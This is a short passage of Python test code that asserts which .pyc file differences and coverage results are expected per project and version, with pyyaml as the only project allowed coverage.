            pyc = [x for x in on["differences"] if x["path"].endswith(".pyc")]
            assert len(pyc) == 1 and pyc[0]["path"] in covered and pyc[0]["path"] not in norm, version
        else:
            assert new == {}, (project, version)
        assert not covered or project == "pyyaml", (project, version)
